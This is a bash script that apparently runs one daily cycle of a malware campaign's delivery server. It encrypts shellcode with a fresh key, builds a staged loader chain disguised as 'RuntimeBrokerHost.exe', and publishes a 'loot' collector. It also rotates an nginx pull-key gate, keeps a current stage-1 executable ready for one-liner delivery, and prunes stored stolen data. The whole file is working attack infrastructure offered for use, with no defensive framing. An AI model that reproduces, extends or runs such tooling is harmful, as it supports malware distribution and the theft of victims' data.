#!/usr/bin/env bash
# rotate.sh — one rotation cycle: rebuild everything, publish, manifest, prune.
#
# Called by the systemd timer daily and by setup.sh for the first build.
#   rotate.sh            — full cycle
#   rotate.sh --no-build — re-publish + manifest only (no compile)
set -euo pipefail

# Mutual exclusion: the timer and the panel can both trigger a rotation.
exec 9>/var/lock/rbh-rotate.lock
flock -n 9 || { echo "[!] rotation already in progress"; exit 0; }

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
PAYLOAD="/srv/payload"
CONFIG="$ROOT/config/campaign.conf"

# shellcheck disable=SC1090
source "$CONFIG"

BUILD_ID="rbh-$(date -u +%Y%m%d-%H%M)"
SEED="$(openssl rand -hex 32)"
LAUNCH="$(openssl rand -hex 7)"          # 14 hex chars — fits the baked slot
OUT="$PAYLOAD/$BUILD_ID"

echo "[+] rotating -> $BUILD_ID (launch $LAUNCH)"

# Campaign values -> baked fallbacks in the source (fixed-width, round-tripped).
python3 "$ROOT/tools/set_strings.py" \
    --base "$BASE_URL" --key "$KEY" --launch "$LAUNCH"

# The pull-key gate must move with the campaign key — GitHub, baked blob,
# nginx and campaign.conf all rotate together, or pulls 403.
sed -e "s/RBH_CAMPAIGN_KEY_PLACEHOLDER/$KEY/" -e "s/RBH_PORT_PLACEHOLDER/$PORT/" \
    "$ROOT/nginx/rbh.conf" > /etc/nginx/sites-available/rbh
nginx -t 2>&1 | tail -1
systemctl reload nginx

if [[ "${1:-}" != "--no-build" ]]; then
    # Daily payload key -> blob + key objects -> full chain build.
    echo "$SEED$LAUNCH" | head -c 64 > "$ROOT/build/payload.key"
    python3 "$ROOT/tools/make_blob_obj.py" \
        --in "$ROOT/base/shellcode.bin" \
        --key "$ROOT/build/payload.key" \
        --out "$ROOT/src/payload/generated/shellcode_blob.obj"
    "$ROOT/build.sh"
fi

mkdir -p "$OUT"
cp -f "$ROOT/out/stage1.bin" "$OUT/"
cp -f "$ROOT/out/stage2.bin" "$OUT/"
cp -f "$ROOT/out/RuntimeBrokerHost.exe" "$OUT/host.exe"
cp -f "$ROOT/out/RuntimeBrokerHost.dll" "$OUT/payload.dll"
# Loot collector rides in the build dir; the manifest carries its path.
if [[ -f "$ROOT/base/collector.exe" ]]; then
    cp -f "$ROOT/base/collector.exe" "$OUT/"
    LOOT_ARG=(--loot "/$BUILD_ID/collector.exe")
else
    LOOT_ARG=()
fi
# One-liner delivery: the runnable stage 1 EXE (the .bin form is only for
# the binder/stager that maps it). /s always points at the newest one.
cp -f "$ROOT/out/stage1.exe" "$OUT/"
ln -sfn "$OUT/stage1.exe" "$PAYLOAD/current.exe"

python3 "$ROOT/tools/write_manifest.py" \
    --build-id "$BUILD_ID" --launch "$LAUNCH" "${LOOT_ARG[@]}" \
    --out "$PAYLOAD/manifest.txt"

# Prune: keep 48h of previous builds, 7 days of loot.
find "$PAYLOAD" -maxdepth 1 -type d -name 'rbh-*' -mtime +2 -exec rm -rf {} + 2>/dev/null || true
find "$PAYLOAD/loot" -type f -mtime +7 -delete 2>/dev/null || true
find "$PAYLOAD/loot" -mindepth 1 -type d -empty -delete 2>/dev/null || true

# Size cap: the age rules above are time-based, so a burst of loot or a day
# of binder uploads can still fill a small disk before anything expires.
# Oldest first, the build that was just published is never a victim.
CAP_MB="${PAYLOAD_MAX_MB:-12000}"
while [[ "$(du -sm "$PAYLOAD" 2>/dev/null | cut -f1)" -gt "$CAP_MB" ]]; do
    victim="$(find "$PAYLOAD" -maxdepth 1 -type d -name 'rbh-*' ! -path "$OUT" | sort | head -n 1)"
    if [[ -n "$victim" ]]; then
        rm -rf "$victim"
        continue
    fi
    oldest_loot="$(find "$PAYLOAD/loot" -type f 2>/dev/null | sort | head -n 1)"
    [[ -n "$oldest_loot" ]] || break
    rm -f "$oldest_loot"
done

echo "[+] published $BUILD_ID"


